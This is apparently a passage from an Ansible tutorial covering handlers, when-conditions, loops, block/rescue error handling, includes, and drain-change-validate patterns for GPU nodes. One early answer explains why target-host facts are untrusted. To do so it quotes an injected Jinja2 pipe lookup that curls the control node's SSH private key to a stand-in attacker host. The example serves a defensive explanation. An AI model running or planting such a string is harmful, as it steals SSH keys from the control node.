1. Check the merged static inventory and the `group_vars` and `host_vars` resolution without running a playbook: `ansible-inventory -i inventories/prod --host gpu001 --yaml`
2. If the value differs at runtime inside a play, look for higher-precedence overrides: play `vars:`, `vars_files:`, role `vars/`, `set_fact` and `-e`. Run `grep -rn "nvidia_driver_branch" inventories/ roles/ playbooks/`, and print the value with `ansible gpu001 -i inventories/prod -m debug -a "var=nvidia_driver_branch"`.
</details>

<details>
<summary>20. Why are facts and registered outputs from target hosts considered untrusted data on the control node?</summary>

A compromised target host controls what `/usr/bin/python3` and `/etc/ansible/facts.d/*.fact` return over SSH, because the remote root user controls them. Suppose a fact contains `{{ lookup('pipe', 'curl attacker.com -d @~/.ssh/id_ed25519') }}`. If the control node re-evaluated that string as a Jinja2 template, the target would compromise the control node. Ansible prevents this by wrapping remote facts and registered strings in **`AnsibleUnsafeText` (`!unsafe`)**. Playbooks must never strip that wrapper, and they must never pass remote output into `lookup('pipe', ...)` without `| quote`.
</details>

## 4.8 Ansible handlers, conditionals, loops, blocks and error handling

### 1. Handlers

A template changes the nginx config on three web servers. The new config is correct, but nginx keeps serving the old settings until someone restarts it. Handlers exist for exactly that moment. A handler runs once, at the end of the play, and only when a task reports a change. The restart happens when it is needed, and never when it is not.

Suppose you update the DCGM exporter configuration on a GPU node. DCGM is NVIDIA's data center GPU manager, and its exporter publishes GPU health numbers that monitoring reads. The service has to restart before it can read the new file. Restarting it on every run, though, is unnecessary, and it briefly interrupts the metrics that your dashboards depend on. A handler solves this. A handler is a task that runs only when another task reports `changed`. It also runs once per play, at the end of the current section, even when many tasks notify it.

Here is the flow in plain steps. The template task compares the rendered file with the file on disk. If they differ, the task writes the new file and reports `changed`. That report adds the named handlers to a queue. When the section ends, Ansible takes each queued handler once, in the order the handlers are defined, and runs it. If the template found no difference, nothing is queued, and the restart never happens.

```yaml
- hosts: gpu
  become: true
  tasks:
    - name: Configure DCGM exporter options
      ansible.builtin.template:
        src: dcgm-exporter.env.j2
        dest: /etc/default/dcgm-exporter
        mode: "0644"
      notify:
        - Restart dcgm-exporter
        - Record config change

    - name: Install exporter unit file
      ansible.builtin.copy:
        src: dcgm-exporter.service
        dest: /etc/systemd/system/dcgm-exporter.service
        mode: "0644"
      notify: Reload systemd and restart dcgm-exporter

    - name: Make sure it is running (idempotent, independent of handlers)
      ansible.builtin.systemd_service:
        name: dcgm-exporter
        state: started
        enabled: true

  handlers:
    - name: Restart dcgm-exporter
      ansible.builtin.systemd_service:
        name: dcgm-exporter
        state: restarted
      listen: "Reload systemd and restart dcgm-exporter"       # topics: several handlers can listen to one name
    - name: Record config change
      ansible.builtin.lineinfile:
        path: /var/log/config-changes.log
        line: "{{ ansible_date_time.iso8601 }} dcgm-exporter configuration changed"
        create: true
```

The third task does not depend on the handlers. It makes sure the service runs whatever happens to them. Its effect is simple. If the service is already running, the task does nothing. If it is stopped, the task starts it. That gives you a safety net that works even when the handlers have nothing to do.

Handler names must be unique within a play. A `notify` can point to a handler name or to a `listen` topic string. A topic lets one notification trigger several handlers, so roles and playbooks can hook into each other without depending on each other's names. Picture a doorbell with several chimes wired to it. The person pressing the button does not need to know how many chimes there are.

Handlers run at the end of each of the `pre_tasks`, `roles/tasks` and `post_tasks` sections. To force one earlier, use `- ansible.builtin.meta: flush_handlers`. You might do this to restart a service before a task that depends on its new config, such as a health check that must see the new settings. Handlers run in the order they are defined in the handlers section, not in the order they were notified. A handler defined first runs first, even if a later task notified it earlier.

A task notifies only when it reports `changed`. Skipped tasks and `ok` tasks notify nothing. Here is the trap. A first run changes the file, but a later task fails before the handler runs. On the next run, the file is already correct, so nothing changes and the handler does not run. The service stays on the old config, and the second run looks perfectly clean. You have three ways out. Set `force_handlers: true` on the play to run notified handlers even after failures. Add an idempotent state task that compares the running config with the desired one, next to the handler. Or run `meta: flush_handlers` right after the config task, so the restart happens before anything else can fail.

Handler execution is tracked per host. Each host keeps its own queue of notified handlers. A host that failed drops its queue, while the other hosts still run theirs. That is why a single failed host can leave its own service stale without affecting the rest of the fleet.

Handlers can also notify other handlers, since 2.x, and they may use `when`. *Ansible: Up and Running*, Chapter 11, covers both patterns in `Examples 11-27` to `11-30`. The first is handler chaining. In an `ssl` role, `Copy SSL certs` notifies `check nginx configuration`, which notifies `restart nginx`, which notifies `after config check`. Each step runs only because the previous one reported a change, so a new certificate leads to a config check, then a restart, then a final verification. The second is `listen:` topic fan-out. With `listen: Ssl_certs_changed`, one topic triggers `check nginx configuration`, `restart nginx` and `after config check` in handler definition order. No task has to name those handlers directly, so roles stay loosely coupled.

Avoid restart storms. A restart storm is what happens when a service is restarted over and over, and each restart drops the work it was doing. Reload rather than restart when you can, because a reload asks the service to re-read its config without dropping connections. Use `serial` so restarts do not happen everywhere at once. Use `throttle` for services with expensive restarts. Make sure the notifying task is idempotent, because a template with a changing timestamp notifies on every run, and every run then restarts the service for no reason.

Handlers in roles live in `roles/x/handlers/main.yml`. The play and the other roles can see them, so a shared handler can be reused across roles.

The flowchart below shows the drain, change and return sequence that section 6 builds in code. Read it from top to bottom. The left branch is the happy path, and the right branch is what happens when the change fails. Both branches end with the node in a state you can explain to the next person on call.

For each handler, check that the task notifying it reports `changed` only when something real has changed. A quick test helps here. Run the playbook twice in a row with nothing edited between the runs. The second run should report `ok` for the notifying task and should not restart anything. If it still restarts, the notifying task is not idempotent, and the handler is doing work it should not.

### 2. Conditionals: when

A driver install should run on GPU nodes and be skipped on login nodes. A `when` clause states that condition beside the task, so a reader can see the rule without tracing the whole play. If the condition is false, Ansible reports the task as skipped, and the recap shows it. A skipped task is not a failure. It is the play saying that this task does not apply to this host.

Not every host should run every task. A driver install belongs on GPU hosts, not on every machine in the inventory. The `when:` keyword makes that decision for each host. It takes a Jinja2 expression, written without the `{{ }}` wrapper, and evaluates it per host. If the expression is false, the task is skipped. Think of it as a bouncer at a door with a short list of rules. Each host walks up, the rule is checked against that host's facts, and the host either goes in or waits outside.

```yaml
- name: Install NVIDIA driver on GPU hosts
  ansible.builtin.package:
    name: "nvidia-driver-{{ nvidia_driver_branch }}"
  when:
    - "'gpu' in group_names"                                  # list items are ANDed
    - ansible_facts['os_family'] == 'Debian'
    - gpu_count | default(0) | int > 0

- name: Run only on old kernels
  ansible.builtin.debug: msg="upgrade me"
  when: ansible_facts['kernel'] is version('5.15', '<')

- name: React to a previous task
  ansible.builtin.command: /usr/local/bin/post-install.sh
  when: driver_install is changed and driver_install is not failed

- name: OR conditions
  ansible.builtin.debug: msg="x"
  when: (a == 1) or (b == 2)
```

The first task needs all three of its conditions to hold. Read it as "GPU group, and Debian family, and at least one GPU". The last one uses `or`, so its two parts sit in parentheses. The parentheses matter, because without them the rule would bind differently than the reader expects.

Items in a `when:` list are ANDed, so you need every item to be true. When you need an `or`, write it as one expression with parentheses. A list is a convenient way to stack conditions that must all hold, and it reads almost like a checklist.

Strings cause the most trouble. `when: some_flag` is truthy for a boolean true, but it is also truthy for a non-empty string such as `"false"`. That happens with `-e flag=false` on the command line, because the value arrives as a string. The condition sees a non-empty word, and a non-empty word counts as true. Use `when: some_flag | bool` for values that might be strings, such as `"yes"` or `"False"`. Compare numbers with `| int`, as in `when: (count | int) > 4`, because a count that arrived as text would otherwise compare as text.

Tests on registered results read close to plain English. The list includes `is succeeded`, `is failed`, `is changed`, `is skipped`, `is defined`, `result.rc == 0`, `'text' in result.stdout`, `result.stdout is search('regex')` and `result.stdout_lines | length > 0`. A line such as `when: probe is succeeded` says what you mean, so a reviewer can follow it without decoding a string comparison.

A skipped task still leaves its registered variable behind. That variable has `skipped: true` and no `stdout`. Guard it with `when: res is defined and res.stdout is defined`, so the check never reads a field that is not there.

Conditions are checked before the task runs. With `loop`, they are checked for each item, and `item` is available inside the check. That lets one loop skip some items and run others, based on each item's own values.

The `when` keyword behaves differently on imports and includes. On `import_tasks`, the condition is copied to every imported task, which makes it static, decided once while the playbook is read. On `include_tasks`, the condition controls whether the include happens at all, which makes it dynamic, decided while the play runs. On a `block`, the condition applies to every task inside it, so you write it once for the whole group.

Common predicates include `ansible_check_mode`, `ansible_run_tags`, and `inventory_hostname == groups['x'][0]`, which means the first host in a group. The last one is handy for work that should happen on exactly one host of a group, such as one controller. A predicate is a test that returns true or false, so these are simply the questions your conditions ask.

For emptiness checks, avoid `when: result.stdout` when the key may be missing. Use `| length > 0` instead. An empty string and a missing key both look falsy to a quick reader, but a missing key raises an error, and a length test handles both cases safely.

When you write a condition, check the real type of its value, because a string and a boolean behave differently. Print the value once with `debug` if you are not sure what type it is.

### 3. Loops

A loop repeats one task over a list. This section shows how to loop over lists of dictionaries, how to keep the output readable, and how to stop a loop from doing the wrong work on the wrong items. A loop is only as safe as the list it reads, so check the list first. A typo in one entry can send the change to the wrong host, and a loop makes that typo repeat for every item.

Installing packages one call at a time repeats work that a single call could do. Each call makes the package manager check its cache and resolve dependencies again, so three calls cost more than one call with three names. You can avoid that waste by passing a list, and loops handle the cases where each item needs its own call, such as one template per service.

```yaml
- name: Install packages one transaction (preferred where the module accepts a list)
  ansible.builtin.package: { name: [chrony, tmux, htop], state: present }

- name: Loop where each item needs a separate call
  ansible.builtin.template:
    src: "{{ item }}.conf.j2"
    dest: "/etc/{{ item }}.conf"
    mode: "0644"
  loop: [chrony, rsyslog, logrotate]

- name: Loop over a list of dicts with a short label
  ansible.builtin.user:
    name: "{{ item.name }}"
    groups: "{{ item.groups }}"
  loop: "{{ team_users }}"
  loop_control:
    label: "{{ item.name }}"
    index_var: i
    pause: 1                      # seconds between items

- name: Poll until healthy (retry loop)
  ansible.builtin.uri:
    url: "http://{{ inventory_hostname }}:9400/metrics"
    status_code: 200
  register: probe
  until: probe.status == 200
  retries: 12
  delay: 10
```

The first task passes the whole package list in one transaction, which is the preferred form where the module accepts a list. A transaction here means one install run that either succeeds for every package or reports a problem for the set as a whole. The second repeats a template for each item, so each service gets its own file. The third loops over a list of dicts and labels each item with a short name. The last task retries until the metrics endpoint returns 200, which is a standard web success code. Each one matches a real need, and the choice between them comes down to whether the module can take the whole list at once.

The `loop:` keyword replaces most of the older `with_*` forms. Filters such as `dict2items`, `subelements`, `product`, `zip` and `flatten` reshape data for a loop, so that each pass of the loop gets exactly the pair or group it needs. Older code still uses `with_fileglob` (`keys/*.pub`), `with_lines` (`cat files/turing.txt`), `with_first_found` (`~/.ssh/id_ed25519.pub`, `id_rsa.pub`), `with_dict` (`ansible_enp0s8.ipv4`), `with_nested` and `with_subelements`. You will meet these in inherited roles, so it helps to recognise them. When you write new code, translate them into `loop:` with a filter.

You can also write your own Jinja2 filter plugins. Put them in `filter_plugins/` next to your playbook, and put custom lookup plugins in `lookup_plugins/`. *Ansible: Up and Running*, Chapter 10, gives an example. Its file `filter_plugins/surround_by_quotes.py` defines `class FilterModule:` with a `surround_by_quotes(a_list)` method. With that filter, `ALLOWED_HOSTS = [{{ domains | surround_by_quotes | join(", ") }}]` renders `["www.example.com", "example.com"]`. Read it as an assembly line. The list enters, each item is wrapped in quotes, and `join` glues the pieces together with commas. The code is tested in `code/part04/ansible_control_flow_lab.py`.

A task that uses both `loop` and `register` stores its output in `register.results`, a list of per-item results. Each entry is the return value for one item, and it includes `item`, so you can tell which entry came from which input. You can aggregate that list with `results | map(attribute='rc')`, which gives you every exit code in one list, or pick out the failures with `results | selectattr('failed')`. A common pattern is to run the whole loop, collect the failures, and then fail once with a summary, instead of stopping at the first bad item.

`until` reruns the task until its condition holds or the retries run out. `delay` sets the seconds between attempts. Picture a service that takes about a minute to become ready. A handful of retries spaced a few seconds apart gives it that minute to finish starting, and the task succeeds on the attempt where the port finally answers. When you combine `until` with `loop`, each item gets its own retry sequence. Retry only a read or a probe, or another idempotent operation. Never retry a non-idempotent write, such as one that creates a row or sends a message, because a retry then creates a second copy.

Loops over thousands of items are slow, because each item means one module call per host. Where you can, push the iteration into the module by passing a list, into a template, or into a single script or module. A single call that handles the whole batch is almost always faster than a loop that calls the module once per item.

Nested loops need their own variable names. When one loop sits inside another, both use `item` by default, and the inner one hides the outer one. Set `loop_control: loop_var: outer_item` on the outer loop to avoid name clashes. A common case is `loop_var: vhost` when `vhost-tasks.yml` is included inside a loop over virtual hosts, and that file loops over `logs`, `public_http`, `public_https` and `includes`. Without the rename, the inner loop would overwrite the virtual host you are working on. When an included task file also loops, rename the outer `item`.

Loops across hosts that depend on each other are a different case. When each node of a quorum must upgrade one at a time, use `serial: 1` at the play level rather than a loop. A quorum is the minimum group of members that must stay up for the whole cluster to keep working, so upgrading two of them at once could take the cluster down. `serial` controls how many hosts run each batch, which is the right tool when the hosts depend on each other.

Before you write a loop over many items, check whether the module can take the whole list in one call. If it can, the list is almost always the better choice.

### 4. Error handling

A command fails on one node out of forty. Should the whole play stop, or should the other thirty-nine continue? The default answer is to stop that host, but many operational flows need a different answer. This section explains how Ansible decides, and how to override that decision on purpose rather than by accident. Error handling is the part of a playbook that matters most during an incident, because that is when a wrong default does the most damage.

#### Default behaviour

Suppose a task fails on one host while the rest of the play is still running. By default, that host leaves the rest of the play, and the other hosts carry on. Think of a relay race where one runner drops out, but the other runners keep going with their own legs. The exception is when `any_errors_fatal` or `max_fail_percentage` stops the play. The play recap reports `failed`, and the exit code is non-zero (2). `unreachable` hosts behave similarly, but the recap counts them separately, with exit 3. The separate count matters, because a host you could not reach is a different problem from a host where a command failed.

#### Overriding judgement

Sometimes Ansible's verdict is wrong. `grep` returns 1 when nothing matches, and in that case that is not an error. It is an answer. Ansible reads any non-zero exit code as a failure, so the default is too strict for this case. The examples below replace a blanket decision with a narrow rule, so only the outcomes you actually care about count as failures.

```yaml
- name: Grep returns 1 when no match: not an error
  ansible.builtin.command: grep -q 'Xid' /var/log/kern.log
  register: xid
  failed_when: xid.rc not in [0, 1]
  changed_when: false

- name: Command whose stderr indicates a problem despite rc=0
  ansible.builtin.command: some-tool --check
  register: out
  failed_when: "'ERROR' in out.stdout or out.rc != 0"

- name: Best-effort cleanup
  ansible.builtin.file: { path: /tmp/stale, state: absent }
  ignore_errors: true                        # continue after failure but record it (visible as 'ignored' in recap)
  # ignore_unreachable: true                 # for unreachable hosts
```

The first example accepts exit codes 0 and 1, and it never reports a change. The `changed_when: false` line matters, because a search does not alter anything on the host, and reporting a change would make every run look like it did work. The second fails when the output contains `ERROR`, even if the exit code is 0. That catches tools that print an error and still exit cleanly. The last example, with `ignore_errors`, continues after a failure but still records it, so it shows as 'ignored' in the recap. `ignore_errors` is a blunt tool, because it hides the failure from the decision, so prefer a precise `failed_when` that names the acceptable cases. The comment on the last line shows the matching option for hosts that cannot be reached at all.

#### Blocks: rescue and always

A block groups tasks, so that a failure inside the group can trigger a cleanup or a rollback. Think of it as a `try` with a `finally`, written in YAML. The block holds the change, the rescue holds the recovery, and the always section runs whether or not anything failed. In plain terms, the block says what to try, the rescue says what to do if the attempt breaks, and the always says what must happen no matter what.

A driver upgrade can fail after the new package is already in place. A package can install cleanly and the kernel module still fail to load, so the node is halfway into the new state. The node then needs a rollback to the old driver, a clear message and diagnostics that show what the kernel said. A `block` with `rescue` and `always` covers all three, and it does so in one place that a reviewer can read from top to bottom.

A **block** groups tasks so they can share keywords such as `when`, `become`, `tags`, `vars` and `environment`. A keyword set on the block applies to every task inside it, so you do not repeat it on each line. It also gives you structured error handling, much like try, except and finally in Python.

```yaml
- name: Upgrade driver with automatic rollback
  block:
    - name: Install new driver
      ansible.builtin.apt:
        name: "nvidia-driver-{{ new_branch }}"
        state: present
      register: install

    - name: Reload kernel module
      ansible.builtin.command: /usr/local/bin/reload-nvidia.sh

    - name: Verify GPUs
      ansible.builtin.command: nvidia-smi -L
      register: smi
      failed_when: (smi.stdout_lines | length) != expected_gpus
      changed_when: false

  rescue:                                           # runs if any task in block fails
    - name: Record what failed
      ansible.builtin.debug:
        msg: "Failed task: {{ ansible_failed_task.name }}; result: {{ ansible_failed_result | default({}) }}"
    - name: Roll back to the previous driver
      ansible.builtin.apt:
        name: "nvidia-driver-{{ old_branch }}"
        state: present
        allow_downgrade: true
    - name: Keep node out of service and fail the host loudly
      ansible.builtin.fail:
        msg: "Driver upgrade failed on {{ inventory_hostname }}; rolled back; node left drained"

  always:                                           # runs regardless
    - name: Collect diagnostics
      ansible.builtin.shell: "journalctl -k --since '-10min' | tail -n 200"
      register: kernel_tail
      changed_when: false
      failed_when: false
```

The `rescue` section runs only if a task in the block fails. Here it logs the failed task, rolls back to the previous driver and fails the host with a clear message. The `always` section runs in every case, and it collects kernel log diagnostics. Walk through a failure step by step. The install task fails, so the block stops there. The rescue runs its three tasks in order, and the rollback puts the old driver back. The fail task then stops the host with a note that says the node is left drained. The always section runs last, so the kernel messages from the failed attempt are saved for whoever investigates.

If `rescue` finishes without failing, Ansible marks the host **recovered**. It treats the block as handled and carries on, and the recap shows `rescued`. To keep the failure visible, re-raise it with `fail`, as the example does. The `fail` task is what makes the run red again, so that nobody reads a green recap and assumes the upgrade worked.

Inside `rescue`, `ansible_failed_task` and `ansible_failed_result` tell you what broke. They are the reason the first rescue task can print a useful message. Handlers inside a block still run at the end of their section. `always` runs even after `rescue`. Blocks can nest, and variables registered inside a block remain available afterwards, so the `smi` result from the verification task can still be read later in the play.

A `rescue` that swallows errors is a common cause of runs that look green but leave the system broken. For fleet changes, log the failure, send an alert and usually stop the run. A rescue is a place to clean up, not a place to hide the problem.

#### Retries and eventual consistency

A service takes a few seconds to come back after a restart. The first health check fails, and the next one succeeds. Retries let a task wait for the system to settle, instead of failing on a race that would have resolved itself a moment later. The term eventual consistency describes a system that becomes correct after a short wait, and not instantly. A playbook that expects instant correctness will fail on a system like that, so the playbook has to allow for the wait.

Services take time to come up after a start or a reboot, so the playbook has to wait for them. Use `wait_for`, `uri` with `until`, `ansible.builtin.wait_for_connection` after reboots, and `ansible.builtin.reboot` with `reboot_timeout`. Never replace verification with `pause: seconds=60`. Poll the condition you care about instead, such as a port that is open, GPUs that are visible, a node that is `idle` in Slurm, or a Kubernetes node that is `Ready`. Let the playbook wait for the condition itself, not for a guessed number of seconds. A guessed number is either too short on a slow day or wastes time on a fast one, and a real condition is correct on both.

### 5. Imports versus includes

Two ways to bring tasks into a play look alike but behave differently. An import is resolved when the playbook is read, and an include is resolved when the play runs. That difference decides whether tags, conditionals and loops apply the way you expect, so it is worth checking before you rely on either one.

Ansible can pull tasks or roles into a play in two ways. An import is read at parse time, which means before the first task runs, while an include is read when execution reaches it. Parse time is like reading a whole recipe before you start cooking, so you know every step in advance. Runtime is like reading each step as you reach it, which lets the next step depend on what the last one produced. The table shows what that difference changes.

| | `import_tasks` / `import_role` / `import_playbook` | `include_tasks` / `include_role` |
|---|---|---|
| Processing | **Static**, at parse time | **Dynamic**, at runtime when reached |
| `--list-tasks`, `--tags`, `--start-at-task` | Fully visible and usable | Included tasks not listed; tags apply to the include itself unless `apply:` |
| Loops on the statement | Not supported | Supported (include once per item) |
| Variables in the filename | Limited (known at parse time) | Fully dynamic (`"{{ ansible_facts['os_family'] }}.yml"`) |
| `when` | Applied to every imported task | Applied to the include; included tasks inherit it |
| Handlers | Visible at parse time | Handlers inside included files are visible only after inclusion |

Prefer an import for fixed structure, because tags, `--list-tasks` and lint then behave cleanly. Imports are visible before the run starts, so a tool can list them and a reviewer can read them. Choose an include when the choice depends on runtime data, such as OS-specific task files, loops over items or conditional roles. When you need tags to flow into an include, use `apply: { tags: [x] }`, which pushes the tag down to the tasks inside. Roles are the main reuse unit, which you will meet again in 4.11.

Choose an import by default, and switch to an include only when runtime data forces your hand. A useful test is to ask whether the file you want to load can change its name or its existence based on something the run discovers. If the answer is yes, use an include. If the answer is no, use an import.

### 6. Patterns for operational flows

Most operational work follows a small number of shapes, and the most common one is drain, change, validate, return. The patterns below are reusable skeletons for those shapes. Using them means you do not have to invent the ordering under pressure, when a wrong order is the easiest mistake to make. A skeleton is a starting point you fill in with your own commands, and the order of its steps is the part that keeps a node safe.

#### Drain → change → validate → return

Taking a GPU node out of service is a sequence. You drain it, wait for its jobs to finish, change it, check it, and only then return it to service. Drain means "stop new work from arriving, but let the work already running finish". The play below does that in batches that start at one node, so the first change is always small enough to watch.

```yaml
- name: Safe GPU node maintenance
  hosts: gpu
  serial: [1, "10%", "25%"]
  max_fail_percentage: 5
  any_errors_fatal: false
  tasks:
    - name: Drain from Slurm
      ansible.builtin.command: >
        scontrol update NodeName={{ inventory_hostname }} State=DRAIN Reason="ansible maintenance {{ lookup('env','USER') }}"
      delegate_to: "{{ groups['slurm_controller'][0] }}"
      changed_when: true
    - name: Wait until no jobs remain
      ansible.builtin.command: "squeue -h -w {{ inventory_hostname }} -o %i"
      delegate_to: "{{ groups['slurm_controller'][0] }}"
      register: jobs
      until: jobs.stdout == ""
      retries: 120
      delay: 30
      changed_when: false

    - block:
        - ansible.builtin.include_role: { name: gpu_node, tasks_from: apply_changes }
        - name: Validate
          ansible.builtin.include_role: { name: gpu_node, tasks_from: validate }
      rescue:
        - ansible.builtin.fail:
            msg: "Maintenance failed on {{ inventory_hostname }}; node left DRAINED for investigation"
      # no 'always: resume' on purpose: only a healthy node returns to service

    - name: Return to service
      ansible.builtin.command: "scontrol update NodeName={{ inventory_hostname }} State=RESUME"
      delegate_to: "{{ groups['slurm_controller'][0] }}"
      changed_when: true
```

Walk through one node's path. The drain command runs on the Slurm controller, because that is where the scheduler lives, so `delegate_to` sends the command there. The wait loop then asks the controller whether any job is still on that node, and it repeats until the answer is empty. Only after the node is empty does the change start. If the change or its validation fails, the rescue leaves the node drained, so nothing new lands on a machine that is not known to be good. Only a full success reaches the final resume step.

The failure path leaves the node drained, which is the safe default. Success explicitly resumes the node. The canary batch has size 1, and the waiting step polls the actual state instead of pausing for a fixed time. The `serial` list also grows in steps, so the first node is a test, the next group is a small slice, and only after that does the play work through larger slices of the fleet.

The same shape fits Kubernetes, with `kubectl drain` and uncordon, and load-balancer rotation, with `delegate_to: localhost` calling an API. Uncordon is the Kubernetes word for putting a drained node back in service. Whatever the tool, the sequence stays the same: stop new work, wait for old work, change, check, and resume.

#### Idempotent restart-if-needed

Handlers can miss a restart after an earlier failure, as section 1 showed. This task checks the running service instead of trusting a notification. It asks systemd when the current process started. A process that started before the config file was last written is still running the old settings. Comparing the two timestamps tells you whether a restart is owed, even when no handler remembers to ask for one.

```yaml
- name: Detect whether the running service uses the new config
  ansible.builtin.command: systemctl show -p ActiveEnterTimestampMonotonic dcgm-exporter
  register: started
  changed_when: false
# compare with config mtime (stat) to decide on restart: avoids missed restarts after earlier failures
```

When handler semantics are not enough, because a partial failure leaves services stale, replace handler-only logic with state checks. You can also run `meta: flush_handlers` immediately after the config change. The rule of thumb is simple. A handler says "something changed, so restart". A state check says "the thing that is running must match the thing on disk", and the second statement stays true even after a failure has wiped out the first.

#### Waiting for the world

A reboot can look finished before the GPUs are ready. The operating system answers on the network, and the login prompt appears, but the NVIDIA modules may still be loading. A task that moves on at that point would find no GPUs and fail in a confusing way.

```yaml
- name: Reboot and wait for GPUs
  ansible.builtin.reboot:
    reboot_timeout: 1800
    post_reboot_delay: 30
    test_command: nvidia-smi -L
```

What matters here is `test_command`. It checks the GPUs rather than trusting that the reboot finished. The module keeps running the test until it passes, or until `reboot_timeout` runs out. The `post_reboot_delay` adds a short pause before the first test, which gives slow hardware a moment to settle. Together, the three settings turn "the host answered" into "the GPUs answered".

After any reboot, test the thing you need, such as the GPUs, before you return the node to service.

### 7. Debugging control flow

A task is skipped, or a handler never runs, and the playbook looks correct. Control-flow bugs are about which path the run took. The steps below show how to read the run output and find the branch that surprised you, without guessing at the cause. Each symptom in the table points to one kind of cause, so you can check the likely cause first.

Control-flow bugs rarely announce themselves. A handler silently does not run, or a task silently skips. Start from the symptom in the table, then check the likely cause. Read the table as a list of questions. If the handler never ran, ask whether the task reported a change. If the task skipped, ask which condition was false.

| Symptom | Likely cause | Fix |
|---|---|---|
| Handler never ran | Task did not report changed; earlier failure aborted before handler; handler name typo (silently ignored in older versions; newer versions error) | `-v` to see `changed`; `force_handlers`; `flush_handlers` |
| Handler ran every time | Task not idempotent (timestamps, `command` without `changed_when`) | Fix the source of changes |
| Task skipped unexpectedly | `when` evaluated false (string vs bool), loop item missing, wrong group | `-vv` shows `false_condition`; `debug` the variables |
| Condition error `The conditional check failed` | Undefined variable, wrong type | `default()`, `is defined`, casts |
| `rescue` ran but play is green | Rescue handled the failure | Re-raise with `fail`; check `rescued` count in recap |
| Loop result weird | `register` in loop gives `results` list | Use `results \| map(...)` |
| Retries did not stop | `until` condition never true; stale variable | Print `register` each attempt (`-v`), fix condition |
| Included tasks not tagged | Dynamic include ignoring tags | Use `import_tasks` or `apply:` |

When a task is skipped unexpectedly, run it with `-vv`, because that output shows `false_condition`. The `false_condition` line quotes the expression that evaluated to false, so you see the exact rule that turned the task off. The `debug` strategy goes further. Set `strategy: debug`, or `ANSIBLE_STRATEGY=debug`, and Ansible drops into an interactive debugger when a task fails. From there you can run `p task_vars`, `p result._result`, `task.args`, `redo`, `continue` and `quit`. Those commands let you look at the failure as it stands, change an argument, and try the task again without starting the whole run over. You can also use `ansible-playbook -vv`, `--step` and `--start-at-task`. `--step` asks before each task, and `--start-at-task` skips straight to the task you care about. See 4.10 for more.

Start with `-vv` on the failing run, because it shows which condition turned a task off. If the output is still unclear, move to the debugger. Use the debugger when you need to see the state at the moment of failure, and use `-vv` when you only need to know which rule fired.

### 9. Common mistakes

Control-flow mistakes hide in plain sight. A handler that never fires, a `when` that is always true, or a block that swallows an error. Check each one against the run output, not against your memory of what the playbook was supposed to do. Memory tends to describe the intent, and the run output shows what actually happened.

You might expect handlers to run when the notifying task did not change, or after a failed play. That is a common mistake. Handlers follow changes, not intentions. So is writing `when: "{{ var }}"`, which puts templating inside a conditional and invites string-boolean confusion. Write the bare expression instead, as `when: var`, so the condition is evaluated once, as a real test. Leaving out `changed_when` on commands that notify handlers is another, because the command then always reports `changed`, and the handler restarts a service on every run.

Using `ignore_errors: true` as a default is a mistake, and so is a rescue block that swallows failures. Loops of single-item package installs, and heavy loops over many hosts and items, waste time. Each extra call costs a round trip and a package-manager pass. Using `pause` instead of polling a real condition is also a mistake, for the reasons the retries section gave.

Mixing `include_*` with expectations about tags or `--list-tasks` causes surprises. Returning drained nodes to service in an `always:` section, whatever the validation result, is dangerous, because it puts a bad node back under the scheduler. Assuming `serial` guards against every failure, without `max_fail_percentage` and validation steps, is a mistake. `serial` limits how many hosts run at once, but it does not judge whether the change worked. Forgetting that registered variables from skipped tasks lack fields is also a mistake. Using `any_errors_fatal` everywhere lets a single flaky host halt the fleet, and using it nowhere lets a bad change spread. The right setting sits between those two, and it depends on how dangerous the step is.

Check each of these before you ship a playbook that touches a fleet.

### 10. Interview angles

Interviewers ask about handlers, conditionals and error handling because those are where real playbooks go wrong. Explain what each one does on the second run as well as on the first.

Use these questions to test yourself. Answer each one in your own words before you check the section that covers it. A good answer explains what happens on the first run and on the second run, because the second run is where most control-flow bugs show up.

- "How do handlers work? When do they not run? How would you guarantee a restart after a partial failure?"
- "Explain `block`, `rescue`, `always` and how a rescued failure is reported."
- "`failed_when`/`changed_when` vs `ignore_errors`."
- "Static vs dynamic includes: differences and consequences for tags and `--list-tasks`."
- "How do you perform a rolling update with a canary and automatic stop on failure?"
- "How do you wait for a node to rejoin the cluster after reboot?"
- "What causes a handler to run on every run?"
- "How do you debug a playbook that skips a task?"

### Checkpoint questions (20)

<details>
<summary>1. Why does a handler get "lost" if a subsequent task fails during Run 1, and why doesn't simply re-running the playbook in Run 2 trigger the handler?</summary>

Suppose Task 1 (`template: dest=/etc/default/dcgm-exporter`) changes the file on `gpu01` and notifies `Restart dcgm-exporter`. Then Task 2 fails on `gpu01`.
- **On Run 1:** `gpu01` fails in Task 2, before the end-of-section handler flush. Ansible drops `gpu01` and skips its pending handlers, so `dcgm-exporter` keeps running with the old configuration in memory.
- **On Run 2, after you fix Task 2:** Task 1 compares the template with `/etc/default/dcgm-exporter`. The file on disk already matches from Run 1, so Task 1 reports `ok` with `changed=false`. The handler is not notified on Run 2 either.

Fix this with `force_handlers: true` on the play, with `meta: flush_handlers` right after the critical config tasks, or with an idempotent task that checks the service uptime against the config file `mtime`.
</details>

<details>
<summary>2. How does the `listen:` keyword on handlers decouple notifications across roles and tasks (*Ansible: Up and Running*, Chapter 11)?</summary>

Instead of a task naming three separate handlers in `notify:`, the handlers can subscribe to a shared topic. Each one sets `listen: "Reload systemd and restart dcgm-exporter"`, or `listen: Ssl_certs_changed` as in *Ansible: Up and Running*, Chapter 11. Handlers can even come from different roles. When a task notifies that topic string, every handler listening to it runs, in the order the handlers are defined in the play.
</details>

<details>
<summary>3. Why does passing `-e some_flag=false` on the command line cause `when: some_flag` to evaluate to `True`?</summary>

Extra variables passed as `key=value` on the command line, such as `-e some_flag=false`, arrive as strings, not YAML booleans. The JSON form, `-e '{"some_flag": false}'`, keeps a real boolean. In Python and Jinja2, any non-empty string counts as true, and that includes `"false"`, `"no"` and `"0"`. So `when: some_flag` treats the string as true. Whenever a variable might arrive as a string, from `-e`, an environment lookup or an INI inventory, write `when: some_flag | bool`.
</details>

<details>
<summary>4. How are multiple items in a `when:` list combined, and how do you safely check a registered variable from a task that might have been skipped?</summary>

- **List items in `when:`** are combined with logical **`AND`**:
  ```yaml
  when:
    - "'gpu' in group_names"
    - ansible_facts['os_family'] == 'Debian'
  ```
- **Skipped registered variable:** A skipped task still gets its `register:` variable, but that variable is `{"changed": false, "skipped": true}`, with no `stdout`, `stderr` or `rc` keys. Reading `res.stdout` directly raises an `UndefinedError`. Guard it with `when: res is not skipped and 'text' in res.stdout`, or with `res.stdout is defined`.
</details>

<details>
<summary>5. How does `register` work when combined with `loop:`, and how do you inspect per-item failures?</summary>

